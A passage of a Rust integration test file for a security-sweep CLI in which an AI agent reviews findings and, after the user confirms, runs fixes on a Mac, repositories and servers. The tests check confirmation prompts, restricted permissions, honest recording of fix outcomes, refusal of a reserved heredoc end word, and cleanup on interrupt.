        text(&silent.stdout).contains("unknown: no result.json"),
        "{}",
        text(&silent.stdout)
    );
    assert_eq!(sandbox.fixes()[0]["outcome"], "unknown");
    let partial = sandbox.cli("partial", &["fix", &key, "--yes"]);
    assert!(!partial.status.success(), "only fixed counts as done");
    assert!(text(&partial.stderr).contains("the fix did not finish: partial, agent exit code 0"));

    assert!(
        sandbox
            .run(&["dismiss", &key, "--reason", "accepted"])
            .status
            .success()
    );
    let dismissed = sandbox.fix(&[&key, "--yes"], "");
    assert!(
        text(&dismissed.stderr).contains(&format!("{key} is dismissed")),
        "dismissed now, with no sweep since: {}",
        text(&dismissed.stderr)
    );
    assert!(sandbox.run(&["undismiss", &key]).status.success());

    // A report edited to carry the heredoc's end word is refused before anything runs.
    let report = sandbox.newest_report_path("github-o--r");
    let edited = fs::read_to_string(&report)
        .unwrap()
        .replace(r#""commands": []"#, r#""commands": ["VIGIL_END"]"#);
    fs::write(&report, &edited).unwrap();
    let malformed = sandbox.fix(&[&key, "--yes"], "");
    assert!(
        text(&malformed.stderr).contains("VIGIL_END is reserved"),
        "{}",
        text(&malformed.stderr)
    );

    // An agent that cannot start is still recorded.
    assert!(sandbox.sweep("issue").status.success());
    sandbox.script("agents/claude", "#!/no/such/interpreter\n");
    let broken = sandbox.fix(&[&key, "--yes"], "");
    assert!(!broken.status.success());
    assert!(text(&broken.stdout).contains("unknown: the agent did not run: cannot start claude"));
    sandbox.script("agents/claude", FAKE_AGENT);

    // With no agent configured, nothing is asked.
    fs::write(
        sandbox.path().join("data/config.toml"),
        "[github]\nrepos = [\"o/r\"]\n",
    )
    .unwrap();
    let no_agent = sandbox.fix(&[&key], "y\n");
    assert!(
        text(&no_agent.stderr).contains("no agent chosen"),
        "{}",
        text(&no_agent.stderr)
    );
    assert!(!text(&no_agent.stderr).contains("[y/N]"));
    fs::write(
        sandbox.path().join("data/config.toml"),
        "agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n",
    )
    .unwrap();

    // The sweep that no longer finds it removed the reports that had it. A real fix changes
    // what the agent reads; the fake gh serves the same file.
    forget_who_judged(&sandbox);
    assert!(sandbox.sweep("ok").status.success());
    let stale = sandbox.fix(&[&key, "--yes"], "");
    assert!(!stale.status.success());
    assert!(
        text(&stale.stderr).contains(&format!(
            "no report has finding {key}: a newer sweep no longer finds it"
        )),
        "{}",
        text(&stale.stderr)
    );
}

const WEB: &str = "agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n\n[[servers]]\nname = \
                   \"web\"\nssh = \"web\"\n";

/// The keys of `server:web`'s issues in its newest report, in report order.
fn web_keys(sandbox: &Sandbox) -> Vec<String> {
    sandbox.newest_report("server-web")["issues"]
        .as_array()
        .expect("a report has issues")
        .iter()
        .map(|i| i["key"].as_str().expect("an issue has a key").to_owned())
        .collect()
}

#[test]
fn fix_all_asks_once_runs_one_agent_and_records_each_item() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);
    assert_eq!(keys.len(), 2);
    let runs = sandbox.runs();

    let declined = sandbox.fix(&["all", "server:web"], "n\n");
    assert!(!declined.status.success());
    let stdout = text(&declined.stdout);
    assert!(
        stdout.starts_with("Fix all 2 on the server web, through `ssh"),
        "{stdout}"
    );
    // Ranked as the popover ranks them: the high one first.
    let first = stdout
        .find("1. server/listening.txt")
        .expect("names the first");
    let second = stdout
        .find("2. server/system.json")
        .expect("names the second");
    assert!(first < second, "{stdout}");
    assert!(stdout.contains("  - bind it locally\n  $ sudo systemctl stop redis\n"));
    assert!(stdout.contains("  $ sudo apt-get install --only-upgrade openssl\n"));
    assert!(
        stdout.contains(
            "\nThe agent runs on this Mac with full access and reads what the server prints"
        ),
        "a server fix says what reaches the agent: {stdout}"
    );
    let stderr = text(&declined.stderr);
    assert!(
        stderr.contains("Run these 2 fixes now with claude, with full access, in one run? [y/N]"),
        "{stderr}"
    );
    assert!(stderr.contains("not confirmed; nothing was run"));
    assert_eq!(sandbox.runs(), runs, "the agent did not run");

    let out = sandbox.cli("fix-all", &["fix", "all", "server:web", "--yes"]);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(!out.status.success(), "one fix failed: {stdout}");
    assert!(
        stderr.contains("not every fix finished: 1 of 2 fixed; "),
        "{stderr}"
    );
    assert!(stderr.contains("2 fixes in one claude run"), "{stderr}");
    assert!(stdout.contains(": fixed: stopped redis\n"), "{stdout}");
    assert!(stdout.contains(": failed: apt is locked\n"), "{stdout}");
    let agent_runs: u32 = sandbox.runs().trim().parse().unwrap();
    let before: u32 = runs.trim().parse().unwrap();
    assert_eq!(agent_runs, before + 1, "one agent run for both");

    let records = sandbox.fixes();
    assert_eq!(records.len(), 2, "one record per item: {records:?}");
    assert_eq!(records[0]["key"], keys[0].as_str());
    assert_eq!(records[0]["outcome"], "fixed");
    assert_eq!(records[1]["key"], keys[1].as_str());
    assert_eq!(records[1]["outcome"], "failed");
    for record in &records {
        assert_eq!(record["target"], "server:web");
        assert_eq!(record["confirmed"], "yes_flag");
        assert_eq!(record["exit_code"], 0);
        assert_eq!(record["started"], records[0]["started"], "one run");
    }
    assert_eq!(
        sandbox.fix_folders(),
        0,
        "the recorded run's folder is deleted"
    );
    let prompt = sandbox.seen("PROMPT.md");
    assert!(prompt.starts_with("# Fix all: server:web"), "{prompt}");
    assert!(prompt.contains("sh -s <<'VIGIL_END'"), "{prompt}");
    assert!(!prompt.contains("{{"), "every placeholder is filled");
    assert!(
        !sandbox.seen("env").contains("GIT_CONFIG_COUNT="),
        "only a repository fix turns git hooks off"
    );
    let briefs: serde_json::Value = serde_json::from_str(&sandbox.seen("fixes.json")).unwrap();
    assert_eq!(briefs[0]["key"], keys[0].as_str());
    assert!(
        briefs[0].get("evidence").is_none(),
        "the sweep's prose stays out"
    );
    assert!(sandbox.path().join("data/prompts/fix-all.md").exists());

    // The fixed one is a reported fix and the failed one still open, each on its own.
    let findings = text(&sandbox.run(&["findings"]).stdout);
    assert!(findings.contains("server:web (swept "), "{findings}");
    assert!(findings.contains("1 open, 1 fix reported"), "{findings}");
}

#[test]
fn fix_all_refuses_a_repository_a_target_without_fixes_and_an_unknown_one() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let repo = sandbox.fix(&["all", "github:o/r", "--yes"], "");
    assert!(
        text(&repo.stderr).contains("each fix opens its own pull request"),
        "{}",
        text(&repo.stderr)
    );
    let mac = sandbox.fix(&["all", "mac", "--yes"], "");
    assert!(
        text(&mac.stderr).contains("mac has no open item with a fix to run"),
        "{}",
        text(&mac.stderr)
    );
    let unknown = sandbox.fix(&["all", "server:db", "--yes"], "");
    assert!(text(&unknown.stderr).contains("server:db is not a configured target"));
}

#[test]
fn fix_all_holds_off_every_other_run_and_keeps_what_was_reported() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);

    // While a Fix all's agent runs, no sweep, fix or other Fix all starts.
    let cli =
        sandbox.start_until_agent_child("fix-all-hang", &["fix", "all", "server:web", "--yes"]);
    for args in [
        vec!["sweep"],
        vec!["fix", &keys[1], "--yes"],
        vec!["fix", "all", "server:web", "--yes"],
    ] {
        let refused = sandbox.cli("ok", &args);
        assert!(!refused.status.success(), "{args:?}");
        assert!(
            text(&refused.stderr).contains("a sweep or fix is running"),
            "{args:?}: {}",
            text(&refused.stderr)
        );
    }
    assert!(!interrupt(cli).status.success());
    let records = sandbox.fixes();
    assert_eq!(records.len(), 2, "{records:?}");
    assert_eq!(
        records[0]["outcome"], "fixed",
        "what the agent reported before it was stopped is kept"
    );
    assert_eq!(records[0]["exit_code"], serde_json::Value::Null);
    assert_eq!(records[1]["outcome"], "unknown");
    assert!(
        records[1]["summary"]
            .as_str()
            .unwrap()
            .starts_with("the agent was stopped partway"),
        "{records:?}"
    );

    // Neither counts as fixed (the first had no exit code), so both run again. An agent that
    // reports only the first leaves the second unknown, saying so.
    let first_only = sandbox.cli("fix-all-first", &["fix", "all", "server:web", "--yes"]);
    assert!(!first_only.status.success());
    let history = sandbox.fixes();
    let last = history.last().expect("the run was recorded");
    assert_eq!(last["key"], keys[1].as_str());
    assert_eq!(last["outcome"], "unknown");
    assert_eq!(
        last["summary"],
        "the agent reported nothing for it in results.jsonl"
    );

    // A planning failure keeps its cause: the CLI prints the whole chain.
    let report = sandbox.newest_report_path("server-web");
    let edited = fs::read_to_string(&report)
        .unwrap()
        .replace("sudo apt-get install --only-upgrade openssl", "VIGIL_END");
    fs::write(&report, edited).unwrap();
    let malformed = sandbox.fix(&["all", "server:web", "--yes"], "");
    let stderr = text(&malformed.stderr);
    assert!(
        stderr.contains("nothing was run: server/system.json"),
        "{stderr}"
    );
    assert!(stderr.contains("VIGIL_END is reserved"), "{stderr}");

    // With both dismissed nothing is left to fix, and nothing runs.
    let runs = sandbox.runs();
    for key in &keys {
        let dismissed = sandbox.run(&["dismiss", key, "--reason", "accepted"]);
        assert!(dismissed.status.success());
    }
    let none = sandbox.fix(&["all", "server:web", "--yes"], "");
    assert!(
        text(&none.stderr).contains("server:web has no open item with a fix to run"),
        "{}",
        text(&none.stderr)
    );
    assert_eq!(sandbox.runs(), runs, "nothing ran");
}

#[test]
fn findings_list_what_is_open_and_one_target_can_be_swept() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    let before = sandbox.run(&["findings"]);
    assert!(before.status.success(), "{}", text(&before.stderr));
    assert_eq!(
        text(&before.stdout),
        "mac: no sweep with a verdict yet\ngithub:o/r: no sweep with a verdict yet\n"
    );

    let only = sandbox.cli("issue", &["sweep", "--target", "github:o/r"]);
    assert!(only.status.success(), "{}", text(&only.stderr));
    assert_eq!(sandbox.runs().trim(), "1", "the Mac was not swept");
    assert!(
        !sandbox
            .target_dir("github-o--r")
            .parent()
            .unwrap()
            .join("mac")
            .exists()
    );
    let key = sandbox.issue_key("github-o--r");

    let listed = text(&sandbox.run(&["findings"]).stdout);
    assert!(
        listed.starts_with("mac: no sweep with a verdict yet\ngithub:o/r (swept "),
        "{listed}"
    );
    assert!(
        listed.contains(&format!(
            "): 1 open\n  not fully checked: CISA KEV, OSV\n  medium   {key}  file \
             github/workflows/ci.yml\n           fix: s\n"
        )),
        "{listed}"
    );

    // A dismissal shows at once, with no sweep between.
    assert!(
        sandbox
            .run(&["dismiss", &key, "--reason", "fine"])
            .status
            .success()
    );
    let json = text(&sandbox.run(&["findings", "--json"]).stdout);
    let lines = jsonl(&json);
    assert_eq!(lines.len(), 2, "{json}");
    assert_eq!(lines[0]["target"], "mac");
    assert!(lines[0]["swept"].is_null());
    assert_eq!(lines[1]["open"], serde_json::json!([]));
    assert_eq!(lines[1]["dismissed"], 1);

    assert!(sandbox.run(&["undismiss", &key]).status.success());
    let json = text(&sandbox.run(&["findings", "--json"]).stdout);
    let repo: serde_json::Value = serde_json::from_str(json.lines().nth(1).unwrap()).unwrap();
    let open = &repo["open"][0];
    assert_eq!(repo["open"].as_array().map(Vec::len), Some(1), "{repo}");
    for (field, value) in [
        ("key", serde_json::json!(key)),
        ("severity", serde_json::json!("medium")),
        ("title", serde_json::json!("file github/workflows/ci.yml")),
        ("name", serde_json::json!("github/workflows/ci.yml")),
        ("version", serde_json::Value::Null),
        ("advisories", serde_json::json!([])),
        ("known_exploited", serde_json::json!(false)),
        ("explanation", serde_json::json!("x")),
        ("fix", serde_json::json!("s")),
        ("commands", serde_json::json!([])),
        ("new", serde_json::json!(false)),
    ] {
        assert_eq!(open[field], value, "{field}: {open}");
    }
    assert!(open["first_seen"].is_string(), "{open}");
    assert!(repo["components"].as_u64().is_some(), "{repo}");

    let mac = sandbox.cli("ok", &["sweep", "--target", "mac"]);
    assert!(mac.status.success(), "{}", text(&mac.stderr));
    assert!(!text(&mac.stdout).contains("# Sweep of github:o/r"));
    let listed = text(&sandbox.run(&["findings"]).stdout);
    assert!(listed.starts_with("mac (swept "), "{listed}");
}

#[test]
fn a_target_name_that_matches_nothing_runs_nothing() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("ok").status.success());
    let unknown = sandbox.cli("ok", &["sweep", "--target", "github:o/x"]);
    assert!(!unknown.status.success());
    assert!(text(&unknown.stderr).contains("github:o/x is not a configured target"));
    let sweeps = || {
        fs::read_dir(sandbox.path().join("data/sweeps"))
            .unwrap()
            .count()
    };
    let (folders, runs) = (sweeps(), sandbox.runs());
    for name in ["github:o", "github:O/R", "server:web"] {
        let out = sandbox.cli("ok", &["sweep", "--target", name]);
        assert!(!out.status.success(), "{name} matches nothing");
    }
    assert_eq!(
        (sweeps(), sandbox.runs()),
        (folders, runs),
        "nothing ran for unknown names"
    );
}

/// Whether process `pid` still runs. Killed processes take a moment to go and nothing signals
/// it, so this waits up to a deadline.
fn gone(pid: &str) -> bool {
    let deadline = Instant::now() + Duration::from_secs(10);
    while Instant::now() < deadline {
        let alive = Command::new("/bin/kill")
            .args(["-0", pid])
            .stderr(Stdio::null())
            .status()
            .expect("kill runs")
            .success();
        if !alive {
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    false
}

/// Starts a sweep with the fake agent in `mode`, presses Ctrl-C once the agent has started a
/// child, and returns the CLI's output and that child's pid.
fn sweep_and_interrupt(sandbox: &Sandbox, mode: &str) -> (Output, String) {
    let out = interrupt(sandbox.start_until_agent_child(mode, &["sweep"]));
    let child = fs::read_to_string(sandbox.child_pid())
        .expect("the agent wrote its child")
        .trim()
        .to_owned();
    (out, child)
}

/// The folders under `data/sweeps`, each with its target folders.
/// Removes every target folder's record of the agent that judged it, so the next sweep runs the
/// agent even on an unchanged bundle: for a fake agent told to answer differently.
fn forget_who_judged(sandbox: &Sandbox) {
    let folders = |dir: &Path| -> Vec<PathBuf> {
        fs::read_dir(dir)
            .expect("the folder exists")
            .filter_map(Result::ok)
            .map(|e| e.path())
            .filter(|p| p.is_dir())
            .collect()
    };
    for sweep in folders(&sandbox.path().join("data/sweeps")) {
        for target in folders(&sweep) {
            drop(fs::remove_file(target.join("judged-by.json")));
        }
    }
}

#[test]
fn an_unchanged_bundle_reuses_the_last_verdict_without_the_agent() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    // The repository alone: what the Mac's bundle holds can change between two sweeps on a
    // busy machine, and then its agent runs, as it should.
    let sweep = |mode: &str| sandbox.cli(mode, &["sweep", "--target", "github:o/r"]);
    assert!(sweep("issue").status.success());
    let first = sandbox.newest_report_path("github-o--r");
    let first_sweep = first
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .file_name()
        .unwrap();
    let key = sandbox.issue_key("github-o--r");

    // An agent that would fail: it is not run.
    let out = sweep("crash");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let second = sandbox.newest_report("github-o--r");
    assert_eq!(second["reused"], first_sweep.to_str().unwrap(), "{second}");
    assert_eq!(second["issues"][0]["key"], key.as_str(), "{second}");
    assert_eq!(second["changes"]["new"], serde_json::json!([]));
    let folder = sandbox.newest_report_path("github-o--r");
    let folder = folder.parent().unwrap();
    assert!(
        !folder.join("agent-1.log").exists(),
        "the agent did not run"
    );
    assert!(
        text(&out.stdout).contains("The agent was not run"),
        "{}",
        text(&out.stdout)
    );

    // And again: the verdict reused is in this bundle too, still dated by the first sweep.
    let out = sweep("crash");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let third = sandbox.newest_report("github-o--r");
    assert_eq!(third["reused"], first_sweep.to_str().unwrap(), "{third}");
    assert_eq!(third["issues"][0]["key"], key.as_str(), "{third}");

    // A verdict the agent gave over a week ago is not reused, however recent its last copy.
    let judged = sandbox
        .newest_report_path("github-o--r")
        .parent()
        .unwrap()
        .join("judged-by.json");
    let record = fs::read_to_string(&judged).unwrap();
    let first_sweep = first_sweep.to_str().unwrap();
    assert!(record.contains(first_sweep), "{record}");
    fs::write(&judged, record.replace(first_sweep, "20201105T100000Z")).unwrap();
    let out = sweep("issue");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let judged_again = sandbox.newest_report("github-o--r");
    assert!(judged_again.get("reused").is_none(), "{judged_again}");
    assert_eq!(judged_again["issues"][0]["key"], key.as_str());

    // Another model is another judge.
    let config = fs::read_to_string(sandbox.path().join("data/config.toml")).unwrap();
    fs::write(
        sandbox.path().join("data/config.toml"),
        format!("{config}\n[models]\nclaude = \"other\"\n"),
    )
    .unwrap();
    assert!(sweep("ok").status.success());
    let fourth = sandbox.newest_report("github-o--r");
    assert!(fourth.get("reused").is_none(), "{fourth}");
    assert_eq!(fourth["changes"]["resolved"], serde_json::json!([key]));
}

/// The fake server's queue, process ids and container uptime, and the fake repository's push
/// and alert times, differ on every sweep: none of them is in the bundle, so the verdict holds.
#[test]
fn a_server_whose_sockets_and_containers_only_aged_reuses_the_last_verdict() {
    let sandbox =
        Sandbox::new("agent = \"claude\"\n\n[[servers]]\nname = \"web\"\nssh = \"web\"\n");
    let sweep = |mode: &str| sandbox.cli(mode, &["sweep", "--target", "server:web"]);
    assert!(sweep("server-issues").status.success());
    let first = sandbox.newest_report_path("server-web");
    let first_sweep = first
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .file_name()
        .unwrap();
    let key = sandbox.issue_key("server-web");

    let out = sweep("crash");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let second = sandbox.newest_report("server-web");
    assert_eq!(second["reused"], first_sweep.to_str().unwrap(), "{second}");
    assert_eq!(second["issues"][0]["key"], key.as_str(), "{second}");
}

fn sweep_folders(sandbox: &Sandbox) -> Vec<(String, Vec<String>)> {
    let names = |dir: &Path| -> Vec<String> {
        let mut names: Vec<String> = fs::read_dir(dir)
            .expect("the sweeps folder exists")
            .filter_map(Result::ok)
            .filter(|e| e.path().is_dir())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        names
    };
    let sweeps = sandbox.path().join("data/sweeps");
    names(&sweeps)
        .into_iter()
        .map(|sweep| {
            let targets = names(&sweeps.join(&sweep));
            (sweep, targets)
        })
        .collect()
}

#[test]
fn ctrl_c_stops_the_agent_and_what_it_started_and_cleans_up() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let (out, child) = sweep_and_interrupt(&sandbox, "hang");
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(130), "{stderr}");
    assert!(stderr.contains("stopping"), "{stderr}");
    assert!(stderr.contains("the sweep was cancelled"), "{stderr}");
    assert!(gone(&child), "the agent's own child is stopped too");
    assert_eq!(
        sweep_folders(&sandbox),
        [],
        "the cancelled sweep's folder is removed"
    );
}

#[test]
fn a_sweep_cancelled_in_its_second_target_keeps_the_first() {
    let sandbox = Sandbox::new("agent = \"claude\"\n[github]\nrepos = [\"o/r\"]\n");
    let (out, child) = sweep_and_interrupt(&sandbox, "second-hangs");
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(130), "{stderr}");
    assert!(gone(&child));
    let folders = sweep_folders(&sandbox);
    assert_eq!(folders.len(), 1, "{folders:?}");
    assert_eq!(folders[0].1, ["mac"], "the repository's folder is removed");
    assert!(sandbox.newest_report_path("mac").exists());
}

/// The review folders in the data folder.
fn review_dirs(sandbox: &Sandbox) -> Vec<PathBuf> {
    fs::read_dir(sandbox.path().join("data/reviews"))
        .into_iter()
        .flatten()
        .filter_map(Result::ok)
        .map(|e| e.path())
        .collect()
}

#[test]
fn review_plans_every_open_item_restricted_and_keeps_the_newest_plan() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);

    let out = sandbox.cli("review", &["review"]);
    let stdout = text(&out.stdout);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(text(&out.stderr).contains("claude is reviewing 2 items"));
    assert!(stdout.starts_with("Fix 1, dismiss 1.\n"), "{stdout}");
    assert!(
        stdout.contains(&format!(
            "Fix (1):\n  server/listening.txt on server:web (high) [{}]\n    redis listens on \
             all addresses\n    fix: close redis\n",
            keys[0]
        )),
        "{stdout}"
    );
    assert!(
        stdout.contains("Dismiss (1):\n  server/system.json"),
        "{stdout}"
    );
    assert!(!stdout.contains("Leave for you"), "{stdout}");

    // The agent ran restricted, writing only its decisions, and was told where the sweep's
    // bundle is.
    let args = sandbox.seen("args");
    assert!(args.contains("Edit(./decisions.json)"), "{args}");
    assert!(!args.contains("bypassPermissions"), "{args}");
    assert!(
        sandbox
            .seen("PROMPT.md")
            .starts_with("# Review the open findings")
    );
    let items: serde_json::Value = serde_json::from_str(&sandbox.seen("items.json")).unwrap();
    let bundle = items[0]["sweep_bundle"].as_str().unwrap();
    assert!(Path::new(bundle).join("PROMPT.md").is_file(), "{bundle}");
    assert_eq!(items[0]["fix_kind"], "run");

    let dirs = review_dirs(&sandbox);
    assert_eq!(dirs.len(), 1);
    let plan = json_file(&dirs[0].join("plan.json"));
    assert_eq!(plan["agent"], "claude");
    assert_eq!(plan["targets"][0]["target"], "server:web");
    assert_eq!(plan["items"][0]["key"], keys[0].as_str());
    assert_eq!(plan["items"][0]["decision"], "fix");
    assert_eq!(plan["items"][1]["decision"], "dismiss");
    assert_eq!(plan["items"][1]["findings"][0], keys[1].as_str());
}

#[test]
fn a_review_asks_only_about_items_that_changed_since_the_last() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);
    assert!(sandbox.cli("review", &["review"]).status.success());
    let dirs = review_dirs(&sandbox);
    let plan = json_file(&dirs[0].join("plan.json"));

    // A second review of the same items keeps the decisions without asking the agent (one
    // that would crash), keeps only its own folder, and prints the plan as JSON when asked.
    std::thread::sleep(Duration::from_millis(1100));
    let before: u32 = sandbox.runs().trim().parse().unwrap();
    let out = sandbox.cli("crash", &["review", "--json"]);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim().parse::<u32>().unwrap(), before);
    let printed: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(
        printed["summary"],
        "Nothing changed since the last review: all 2 items keep its decisions."
    );
    // It took no time, so it does not pace the next review's progress bar.
    assert!(printed["finished"].is_null(), "{printed}");
    assert_eq!(printed["items"][0]["decision"], "fix");
    assert_eq!(printed["items"][1]["decision"], "dismiss");
    assert_eq!(printed["items"][1]["reason"], plan["items"][1]["reason"]);
    let now = review_dirs(&sandbox);
    assert_eq!(now.len(), 1);
    assert_ne!(now[0], dirs[0]);

    // An item that changed is asked about alone; the other keeps its decision.
    let decided = now[0].join("decided.json");
    let mut file = json_file(&decided);
    file["items"][0]["input"]["severity"] = "low".into();
    fs::write(&decided, file.to_string()).unwrap();
    std::thread::sleep(Duration::from_millis(1100));
    let out = sandbox.cli("review-fix-every", &["review", "--json"]);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim().parse::<u32>().unwrap(), before + 1);
    assert!(
        text(&out.stderr).contains("claude is reviewing 1 item\n"),
        "{}",
        text(&out.stderr)
    );
    let asked = json_file(&review_dirs(&sandbox)[0].join("bundle/items.json"));
    assert_eq!(asked.as_array().unwrap().len(), 1, "{asked}");
    assert_eq!(asked[0]["key"], keys[0].as_str());
    let printed: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    assert!(
        printed["summary"]
            .as_str()
            .unwrap()
            .ends_with("1 unchanged items keep the last review's decisions."),
        "{printed}"
    );
    assert_eq!(printed["items"][1]["decision"], "dismiss", "{printed}");

    // Decisions that cannot be read keep nothing: the agent is asked about every item.
    fs::write(review_dirs(&sandbox)[0].join("decided.json"), "{").unwrap();
    std::thread::sleep(Duration::from_millis(1100));
    let out = sandbox.cli("review-fix-every", &["review"]);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim().parse::<u32>().unwrap(), before + 2);
    let asked = json_file(&review_dirs(&sandbox)[0].join("bundle/items.json"));
    assert_eq!(asked.as_array().unwrap().len(), 2, "{asked}");

    // Another model is another reviewer: nothing is reused, and the agent is asked.
    let config = sandbox.path().join("data/config.toml");
    let text_now = fs::read_to_string(&config).unwrap();
    fs::write(
        &config,
        format!("{text_now}\n[models]\nclaude = \"other\"\n"),
    )
    .unwrap();
    std::thread::sleep(Duration::from_millis(1100));
    assert!(!sandbox.cli("crash", &["review"]).status.success());
    assert_eq!(sandbox.runs().trim().parse::<u32>().unwrap(), before + 3);
}

#[test]
fn a_rejected_plan_is_retried_once_with_its_problems() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);
    let before: u32 = sandbox.runs().trim().parse().unwrap();

    let out = sandbox.cli("review-retry", &["review"]);
    assert!(out.status.success(), "{}", text(&out.stderr));
    let after: u32 = sandbox.runs().trim().parse().unwrap();
    assert_eq!(after, before + 2);
    let retry = sandbox.seen("args");
    assert!(
        retry.contains(&format!("- no decision for {}", keys[1])),
        "{retry}"
    );
    let dir = &review_dirs(&sandbox)[0];
    assert!(dir.join("bundle/decisions.rejected.json").is_file());
    assert!(dir.join("agent-2.log").is_file());
}

#[test]
fn a_review_with_nothing_open_runs_no_agent() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("ok").status.success());
    let runs = sandbox.runs();
    let out = sandbox.cli("review", &["review"]);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(text(&out.stderr).contains("nothing is open to review"));
    assert_eq!(text(&out.stdout), "");
    assert_eq!(sandbox.runs(), runs);
    assert_eq!(review_dirs(&sandbox), Vec::<PathBuf>::new());
}

#[test]
fn a_review_that_writes_no_plan_fails_and_keeps_its_log() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let out = sandbox.cli("crash", &["review"]);
    assert!(!out.status.success());
    let stderr = text(&out.stderr);
    assert!(stderr.contains("no plan: claude exited with"), "{stderr}");
    let dir = &review_dirs(&sandbox)[0];
    assert!(dir.join("agent-1.log").is_file());
    assert!(!dir.join("plan.json").exists());
}

/// Runs `vigil apply` with `args`, the fake agent in `mode`, answering `answer`.
fn apply(sandbox: &Sandbox, mode: &str, args: &[&str], answer: &str) -> Output {
    let mut child = sandbox
        .command(mode)
        .arg("apply")
        .args(args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("the test binary was built by cargo");
    child
        .stdin
        .take()
        .expect("stdin is piped")
        .write_all(answer.as_bytes())
        .expect("the CLI reads its answer");
    child.wait_with_output().expect("the CLI finishes")
}

/// The dismissals in the data folder.
fn dismissals(sandbox: &Sandbox) -> serde_json::Value {
    fs::read_to_string(sandbox.path().join("data/state/dismissals.json"))
        .map_or(serde_json::Value::Null, |text| {
            serde_json::from_str(&text).expect("dismissals.json is JSON")
        })
}

#[test]
fn apply_shows_the_plan_asks_once_dismisses_and_fixes_then_refuses_a_second_time() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);
    assert!(sandbox.cli("review", &["review"]).status.success());
    let runs = sandbox.runs();

    let declined = apply(&sandbox, "fix-all-first", &[], "n\n");
    assert!(!declined.status.success());
    let stdout = text(&declined.stdout);
    assert!(
        stdout.contains("by claude: Fix 1, dismiss 1.\n"),
        "{stdout}"
    );
    assert!(
        stdout.contains(&format!(
            "\nDismiss 1:\n  server/system.json on server:web [{}]: openssl is patched\n",
            keys[1]
        )),
        "{stdout}"
    );
    assert!(
        stdout.contains("\nFix 1 on the server web, through `ssh "),
        "{stdout}"
    );
    assert!(
        stdout.contains(&format!(
            ", with claude, in order, in one run:\n1. server/listening.txt ({}): close redis\n  - \
             bind it locally\n  $ sudo systemctl stop redis\n",
            keys[0]
        )),
        "{stdout}"
    );
    let stderr = text(&declined.stderr);
    assert!(
        stderr.contains("Apply the plan: dismiss 1 item and run 1 fix with full access? [y/N]"),
        "{stderr}"
    );
    assert!(
        stderr.contains("not confirmed; nothing was run"),
        "{stderr}"
    );
    assert_eq!(sandbox.runs(), runs, "the agent did not run");
    assert_eq!(dismissals(&sandbox), serde_json::Value::Null);

    let out = apply(&sandbox, "fix-all-first", &[], "y\n");
    let stdout = text(&out.stdout);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(stdout.contains("dismissed 1 finding\n"), "{stdout}");
    assert!(
        stdout.contains("server:web: fixed: 1 of 1 fixed"),
        "{stdout}"
    );
    assert!(text(&out.stderr).contains("fix run 1 of 1: server:web"));
    assert_eq!(
        dismissals(&sandbox)[&keys[1]]["reason"],
        "the review: openssl is patched"
    );
    let [record] = &sandbox.fixes()[..] else {
        panic!("one fix recorded")
    };
    assert_eq!(record["key"], keys[0].as_str());
    assert_eq!(record["outcome"], "fixed");
    let applied = json_file(&review_dirs(&sandbox)[0].join("applied.json"));
    assert_eq!(applied["dismissed"][0], keys[1].as_str());
    assert_eq!(applied["runs"][0]["outcome"], "fixed");
    assert!(applied["finished"].is_string());

    let again = apply(&sandbox, "fix-all-first", &["--yes"], "");
    assert!(!again.status.success());
    assert!(text(&again.stderr).contains("this plan was applied already"));
}

#[test]
fn apply_refuses_a_plan_a_sweep_overtook_and_without_a_plan() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let none = apply(&sandbox, "ok", &["--yes"], "");
    assert!(!none.status.success());
    assert!(text(&none.stderr).contains("there is no plan; run a review first"));

    assert!(sandbox.cli("review", &["review"]).status.success());
    std::thread::sleep(Duration::from_millis(1100));
